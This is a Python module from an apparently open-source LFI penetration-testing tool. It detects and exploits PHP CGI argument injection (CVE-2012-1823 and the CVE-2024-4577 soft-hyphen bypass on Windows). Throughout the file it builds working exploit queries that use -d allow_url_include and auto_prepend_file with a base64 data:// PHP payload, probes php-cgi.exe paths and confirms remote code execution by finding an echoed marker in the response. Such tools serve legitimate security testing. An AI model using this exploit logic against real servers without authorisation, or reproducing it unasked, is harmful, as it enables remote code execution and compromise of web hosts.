# BTteaLFI
# Copyright (C) 2024-2025 BTtea
#
# This file is licensed under GPLv2. See LICENSE.txt for details.

import base64
from lib.techniques.base import BaseTechnique, Finding
from lib.logger import random_string


class PhpCgiTechnique(BaseTechnique):
    """Detect and exploit PHP CGI argument injection.

    CVE-2012-1823:
        When PHP runs as CGI and the query string contains no literal
        ``=``, PHP treats the query string (split on ``+``) as CLI
        arguments.  By passing ``-d allow_url_include=1
        -d auto_prepend_file=data://...`` we achieve RCE.
        Detection: send ``?-s`` and check for PHP source display.

    CVE-2024-4577:
        The fix for CVE-2012-1823 rejects query strings whose
        URL-decoded form starts with ``-``.  On Windows, the soft
        hyphen ``\\xAD`` (``%AD``) is mapped to ``-`` via Best-Fit
        character mapping, bypassing the check.
        Detection: request known ``php-cgi.exe`` paths and check
        for a 500 response indicating CGI processing.
    """

    technique_id = 'CGI'
    technique_name = 'PHP CGI'

    PHP_CGI_EXE_PATHS = [
        '/php-cgi/php-cgi.exe',
        '/cgi-bin/php-cgi.exe',
        '/php-cgi.exe',
    ]

    def test(self, parts, injection_index, http_method, param_label=None):
        param_name = param_label or f'#{injection_index + 1}*'
        return self._run_cgi_tests(param_name)

    def test_parameterless(self):
        """Test CGI argument injection without any LFI injection point."""
        return self._run_cgi_tests('N/A')

    def _run_cgi_tests(self, param_name):
        if self.config.backend_app not in ('php', 'all'):
            return None

        msg = "testing PHP CGI argument injection (CVE-2012-1823 / CVE-2024-4577)"
        if self._should_skip(msg):
            return None
        self.logger.info(msg)

        # CVE-2012-1823: PHP CGI argument injection
        result = self._test_cve_2012_1823(param_name)
        if result:
            return result

        # CVE-2024-4577: soft hyphen bypass (Windows php-cgi.exe)
        result = self._test_cve_2024_4577(param_name)
        if result:
            return result

        return None

    # ------------------------------------------------------------------
    # Shared helpers
    # ------------------------------------------------------------------

    def _build_marker_payload(self):
        """Build a ``data://`` URI with base64-encoded PHP marker code.

        Uses ``<?php echo "MARKER";; //`` (24 bytes) which guarantees
        base64 output contains **only** alphanumeric characters:

        - 24 bytes is divisible by 3 → no ``=`` padding (a literal
          ``=`` in the query string would cause PHP CGI to treat it
          as normal GET parameters instead of CLI arguments).
        - ``//`` (PHP line comment) replaces ``?>`` — the closing tag
          is unnecessary for ``auto_prepend_file``, and ``?>``
          (``0x3E``) always maps to base64 index 62 (``+``).
        - The marker is all letters (A-Za-z), whose bytes start with
          ``01`` — the resulting 6-bit base64 indices never reach 62
          (``+``) or 63 (``/``).
        """
        marker = random_string()
        php_code = f'<?php echo "{marker}";; //'
        b64 = base64.b64encode(php_code.encode()).decode()
        data_uri = f'data://text/plain%3bbase64,{b64}'
        return marker, data_uri

    def _build_cgi_queries(self, data_uri, soft_hyphen=False):
        """Build CGI exploit query string variants to try.

        All ``=`` are encoded as ``%3d`` so the raw query string
        contains no literal ``=`` — PHP CGI only processes query
        strings as CLI arguments when no ``=`` is present.

        Returns a list of query strings to try in order:
        1. allow_url_include=1 + auto_prepend_file
        2. allow_url_include=1 + allow_url_fopen=1 + auto_prepend_file
        3. auto_prepend_file only (no allow_url_include)
        4. allow_url_fopen=1 + auto_prepend_file (no allow_url_include)
        """
        d = '%ADd' if soft_hyphen else '-d'
        prefixes = [
            f'{d}+allow_url_include%3d1',
            f'{d}+allow_url_include%3d1+{d}+allow_url_fopen%3d1',
            '',
            f'{d}+allow_url_fopen%3d1',
        ]
        queries = []
        for prefix in prefixes:
            if prefix:
                q = f'{prefix}+{d}+auto_prepend_file%3d{data_uri}'
            else:
                q = f'{d}+auto_prepend_file%3d{data_uri}'
            queries.append((q, prefix))
        return queries

    # ------------------------------------------------------------------
    # CVE-2012-1823: PHP CGI argument injection
    # ------------------------------------------------------------------

    def _test_cve_2012_1823(self, param_name):
        """Detect PHP CGI via ``?-s`` source display, then try RCE."""
        target = self.config.target.parsed_url
        base_url = f'{target.protocol}://{target.netloc}{target.uri}'

        # Step 1: detect PHP CGI with -s (source display)
        self.logger.info(
            "checking if target runs PHP CGI (CVE-2012-1823)")
        check_url = f'{base_url}?-s'

        resp = self.client.send_request(url_override=check_url)
        if resp == 'Q':
            return 'Q'
        if not resp or resp == '':
            return None

        body = resp.body
        is_cgi = any(kw in body for kw in (
            '<?php', '<?=', '<code>', '<span style="color:'))

        if not is_cgi:
            self.logger.info(
                "target does not appear to be PHP CGI "
                "(no source display via ?-s)")
            return None

        self.logger.info(
            "PHP CGI detected (source display via ?-s)", bold=True)

        # Step 2: attempt RCE via auto_prepend_file + data://
        marker, data_uri = self._build_marker_payload()
        queries = self._build_cgi_queries(data_uri, soft_hyphen=False)

        self.logger.info(
            "attempting CVE-2012-1823 RCE via "
            "auto_prepend_file + data://")

        for query, cgi_prefix in queries:
            exploit_url = f'{base_url}?{query}'
            self.logger.payload(exploit_url)

            resp2 = self.client.send_request(url_override=exploit_url)
            if resp2 == 'Q':
                return 'Q'

            if resp2 and resp2 != '' and marker in resp2.body:
                self.logger.info(
                    f"target is vulnerable to CVE-2012-1823 — "
                    f"remote code execution achieved via PHP CGI "
                    f"argument injection + data:// inclusion!",
                    bold=True)
                return Finding(
                    http_method='GET',
                    param_name=param_name,
                    technique_type='CVE-2012-1823 (PHP CGI)',
                    payload=query,
                    move=0,
                    extra={'cgi_prefix': cgi_prefix},
                )

        self.logger.info(
            "PHP CGI detected but CVE-2012-1823 RCE failed "
            "(auto_prepend_file may be restricted)")
        return None

    # ------------------------------------------------------------------
    # CVE-2024-4577: soft hyphen bypass (Windows)
    # ------------------------------------------------------------------

    def _test_cve_2024_4577(self, param_name):
        """Detect ``php-cgi.exe`` via 500 response, then try RCE
        using the soft hyphen (``%AD``) bypass."""
        target = self.config.target.parsed_url
        origin = f'{target.protocol}://{target.netloc}'

        self.logger.info(
            "checking for php-cgi.exe (CVE-2024-4577)")

        # Step 1: find php-cgi.exe
        cgi_path = None
        for path in self.PHP_CGI_EXE_PATHS:
            check_url = f'{origin}{path}'
            self.logger.debug(f"checking {check_url}")

            resp = self.client.send_request(url_override=check_url)
            if resp == 'Q':
                return 'Q'
            if not resp or resp == '':
                continue

            if resp.status_code == 500:
                cgi_path = path
                self.logger.info(
                    f"php-cgi.exe found at '{path}' "
                    f"(500 response)", bold=True)
                break

        if not cgi_path:
            self.logger.info("php-cgi.exe not found")
            return None

        # Step 2: attempt RCE via soft hyphen bypass + data://
        marker, data_uri = self._build_marker_payload()
        queries = self._build_cgi_queries(data_uri, soft_hyphen=True)

        self.logger.info(
            "attempting CVE-2024-4577 RCE via "
            "soft hyphen bypass + data://")

        for query, cgi_prefix in queries:
            exploit_url = f'{origin}{cgi_path}?{query}'
            self.logger.payload(exploit_url)

            resp2 = self.client.send_request(url_override=exploit_url)
            if resp2 == 'Q':
                return 'Q'

            if resp2 and resp2 != '' and marker in resp2.body:
                self.logger.info(
                    f"target is vulnerable to CVE-2024-4577 — "
                    f"remote code execution achieved via PHP CGI "
                    f"argument injection bypass (soft hyphen %%AD) "
                    f"+ data:// inclusion!", bold=True)
                return Finding(
                    http_method='GET',
                    param_name=param_name,
                    technique_type='CVE-2024-4577 (PHP CGI)',
                    payload=query,
                    move=0,
                    extra={
                        'cgi_path': cgi_path,
                        'cgi_prefix': cgi_prefix,
                    },
                )

        self.logger.info(
            "php-cgi.exe found but CVE-2024-4577 RCE failed")
        return None
